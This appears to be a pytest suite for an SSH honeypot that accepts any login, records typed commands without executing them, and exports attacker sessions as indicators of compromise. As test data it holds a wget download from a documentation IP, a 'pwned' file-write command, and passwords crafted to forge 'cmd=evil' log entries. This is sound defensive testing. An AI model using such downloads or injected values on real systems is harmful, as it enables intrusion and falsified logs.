"""SSH trap: a real SSH handshake, every login accepted, typed commands recorded and NEVER executed."""
import asyncio
import os

import pytest

asyncssh = pytest.importorskip("asyncssh")
import ssh_trap 


def test_shell_answers_from_a_fixed_table_and_runs_nothing(tmp_path):
    marker = tmp_path / "pwned"
    sh = ssh_trap.FakeShell()
    assert "root" in sh.run("whoami")
    assert "Linux" in sh.run("uname -a")
    sh.run(f"touch {marker}; echo hi > {marker}")
    assert not marker.exists()                       # nothing is executed, whatever the command says
    assert "command not found" in sh.run("definitelynotacommand") or sh.run("definitelynotacommand") != ""


def test_line_and_count_limits():
    sh = ssh_trap.FakeShell()
    assert sh.record("a" * 5000) == "a" * ssh_trap.MAX_CMD
    for _ in range(ssh_trap.MAX_CMDS + 10):
        sh.record("ls")
    assert len(sh.commands) == ssh_trap.MAX_CMDS


def test_creds_string_matches_the_ioc_format():
    s = ssh_trap.creds_entry("root", "hunter2", ["uname -a", "wget http://198.51.100.9/x"], "SSH-2.0-libssh")
    assert s.startswith("ssh=SSH-2.0-libssh | login=root:hunter2 | cmd=uname -a | cmd=wget http://198.51.100.9/x")
    assert "|" not in ssh_trap.creds_entry("a|b", "c", [], "")[len("login="):].split(" | ")[0].replace("a|b", "")


def test_host_key_is_created_once(tmp_path):
    p = tmp_path / "k"
    k1 = ssh_trap.host_key(str(p))
    assert os.path.exists(p) and oct(os.stat(p).st_mode & 0o777) == "0o600"
    assert ssh_trap.host_key(str(p)).export_public_key() == k1.export_public_key()


def test_end_to_end(tmp_path):
    asyncio.run(_end_to_end(tmp_path))


async def _end_to_end(tmp_path):
    events = []
    srv = await ssh_trap.listen("127.0.0.1", 0, str(tmp_path / "k"), on_session=lambda **kw: events.append(kw))
    port = srv.sockets[0].getsockname()[1]
    async with asyncssh.connect("127.0.0.1", port, username="root", password="x", known_hosts=None) as c:
        r = await c.run("uname -a; id", check=False)
        assert "Linux" in r.stdout
    await asyncio.sleep(0.2)
    srv.close()
    await srv.wait_closed()
    assert events and events[0]["user"] == "root" and "uname -a; id" in events[0]["commands"]


def test_connection_limit(tmp_path, monkeypatch):
    monkeypatch.setattr(ssh_trap, "MAX_PER_IP", 1)

    async def run():
        srv = await ssh_trap.listen("127.0.0.1", 0, str(tmp_path / "k"), on_session=lambda **kw: None)
        port = srv.sockets[0].getsockname()[1]
        c1 = await asyncssh.connect("127.0.0.1", port, username="a", password="b", known_hosts=None)
        refused = False
        try:
            await asyncssh.connect("127.0.0.1", port, username="a", password="b", known_hosts=None)
        except (asyncssh.Error, OSError):
            refused = True
        c1.close()
        srv.close()
        return refused

    assert asyncio.run(run())
    assert not ssh_trap._open


@pytest.fixture
def notice(monkeypatch):
    def setup(text, share=100):
        monkeypatch.setattr(ssh_trap, "NOTICE", "")
        monkeypatch.setattr(ssh_trap, "NOTICE_SHARE", 50)
        ssh_trap.configure(text, share)
    yield setup
    ssh_trap.configure("", 50)


def test_notice_is_off_by_default():
    ssh_trap.configure("", 50)
    sh = ssh_trap.FakeShell()
    assert sh.notice == "" and sh.notice_group == ""
    assert "motd" not in sh.run("cat /etc/motd") or "not found" in sh.run("cat /etc/motd")
    assert "notice=" not in ssh_trap.creds_entry("root", "x", ["id"], "")


def test_notice_is_cleaned_and_limited(notice):
    notice("a\x00b\x1b[31m" + "x" * 1000, 150)
    assert "\x00" not in ssh_trap.NOTICE and "\x1b" not in ssh_trap.NOTICE
    assert len(ssh_trap.NOTICE) <= ssh_trap.MAX_NOTICE and ssh_trap.NOTICE_SHARE == 100
    notice("text", "bad")
    assert ssh_trap.NOTICE_SHARE == 50


def test_notice_groups_and_motd(notice):
    notice("This system is monitored.", 100)
    sh = ssh_trap.FakeShell()
    assert sh.notice_group == "yes" and sh.run("cat /etc/motd") == "This system is monitored."
    notice("This system is monitored.", 0)
    ctl = ssh_trap.FakeShell()
    assert ctl.notice_group == "no" and ctl.notice == "" and "monitored" not in ctl.run("cat /etc/motd")
    assert ssh_trap.creds_entry("root", "x", ["id"], "", "no").endswith(" | notice=no")


def test_notice_share_splits_sessions(notice):
    notice("x", 50)
    groups = [ssh_trap.FakeShell().notice_group for _ in range(400)]
    assert 100 < groups.count("yes") < 300 and groups.count("yes") + groups.count("no") == 400


def test_notice_is_recorded_end_to_end_and_the_ioc_export_ignores_it(tmp_path, notice):
    import ioc
    notice("This system is monitored.", 100)

    async def run():
        events = []
        srv = await ssh_trap.listen("127.0.0.1", 0, str(tmp_path / "k"), on_session=lambda **kw: events.append(kw))
        port = srv.sockets[0].getsockname()[1]
        async with asyncssh.connect("127.0.0.1", port, username="root", password="x", known_hosts=None) as c:
            r = await c.run("cat /etc/motd", check=False)
            assert "monitored" in r.stdout
        await asyncio.sleep(0.2)
        srv.close()
        await srv.wait_closed()
        return events

    ev = asyncio.run(run())
    assert ev and ev[0]["notice"] == "yes"
    payload = "[" + ssh_trap.creds_entry(ev[0]["user"], ev[0]["password"], ev[0]["commands"], ev[0]["client"], ev[0]["notice"]) + "] "
    out = ioc.build([{"src_ip": "8.8.4.4", "ts": "2026-12-18T10:00:00", "protocol": "ssh", "payload": payload}], lambda i: True, lambda i: False)
    assert out["commands"][0]["command"] == "cat /etc/motd" and out["ips"][0]["ip"] == "8.8.4.4"


@pytest.mark.parametrize("share,expected", [(100, ["This system is monitored.\n"]), (0, [])])
def test_a_command_only_session_gets_the_notice_before_login(tmp_path, notice, share, expected):
    # scanners and agents send one command and never see a welcome text, so the notice is an SSH authentication banner
    notice("This system is monitored.", share)
    seen = []

    class Client(asyncssh.SSHClient):
        def auth_banner_received(self, msg, lang):
            seen.append(msg)

    async def run():
        srv = await ssh_trap.listen("127.0.0.1", 0, str(tmp_path / "k"), on_session=lambda **kw: None)
        port = srv.sockets[0].getsockname()[1]
        async with asyncssh.connect("127.0.0.1", port, username="root", password="x", known_hosts=None, client_factory=Client) as c:
            r = await c.run("uname -a", check=False)
            assert "monitored" not in r.stdout                     # the output of the command stays untouched
        await asyncio.sleep(0.2)
        srv.close()
        await srv.wait_closed()

    asyncio.run(run())
    assert seen == expected


def _trap(tmp_path, client):
    """Runs `client(port)` against the trap; returns its recorded sessions."""
    async def run():
        events = []
        srv = await ssh_trap.listen("127.0.0.1", 0, str(tmp_path / "k"), on_session=lambda **kw: events.append(kw))
        try:
            await client(srv.sockets[0].getsockname()[1])
            await asyncio.sleep(0.3)
        finally:
            srv.close()
        return events
    return asyncio.run(run())


def test_variables_sent_by_the_client_are_not_kept(tmp_path, monkeypatch):
    kept = []
    handle = ssh_trap._handle

    async def spy(process):
        kept.append(dict(process.channel.get_environment()))
        await handle(process)

    monkeypatch.setattr(ssh_trap, "_handle", spy)

    async def client(port):
        async with asyncssh.connect("127.0.0.1", port, username="a", password="b", known_hosts=None) as c:
            await c.run("id", env={"V%d" % i: "x" * 1000 for i in range(50)}, check=False)

    _trap(tmp_path, client)
    assert kept == [{}]


@pytest.mark.parametrize("sent,client", [(b"SSH-2.0-Scanner_1\r\n", "SSH-2.0-Scanner_1"), (b"", ""),
                                         (b"GET / HTTP/1.1\r\nHost: x\r\n\r\n", "")], ids=["banner", "nothing", "http"])
def test_a_connection_without_a_login_is_recorded(tmp_path, sent, client):
    async def connect(port):
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        writer.write(sent)
        await writer.drain()
        await asyncio.sleep(0.1)
        writer.close()

    events = _trap(tmp_path, connect)
    assert [(e["client"], e["user"], e["commands"], e["notice"]) for e in events] == [(client, "", [], "")]
    entry = ssh_trap.creds_entry("", "", [], client)
    assert entry == ("ssh=" + client if client else "")


def test_a_client_that_never_reads_is_cut_off(tmp_path, monkeypatch):
    monkeypatch.setattr(ssh_trap, "MAX_UNREAD", 200000)
    monkeypatch.setattr(ssh_trap, "PACE", 0)
    alive = []

    async def client(port):
        c = await asyncssh.connect("127.0.0.1", port, username="a", password="b", known_hosts=None)
        p = await c.create_process(window=0x7fffffff, encoding=None)
        c._transport.pause_reading()
        for _ in range(60):
            p.channel._send_window = 1 << 30            # it only assumes that the window was given back
            p.stdin.write((b"id;" * 99 + b"\n") * 20)
            await asyncio.sleep(0.1)
            if not ssh_trap._by_conn:
                break
        alive.append(len(ssh_trap._by_conn))
        c.abort()

    _trap(tmp_path, client)
    assert alive == [0]


def test_a_password_cannot_forge_an_entry_or_send_control_characters():
    for bad in ("x | cmd=evil", "x | | cmd=evil", "x | | | cmd=evil", "x |\r| cmd=evil", "x\n|\n| cmd=evil"):
        assert not any(e.startswith("cmd=") for e in ssh_trap.creds_entry("a", bad, [], "").split(" | ")), bad
    assert "\x1b" not in ssh_trap.creds_entry("a", "\x1b[31m", ["\x1b]0;x\x07"], "")
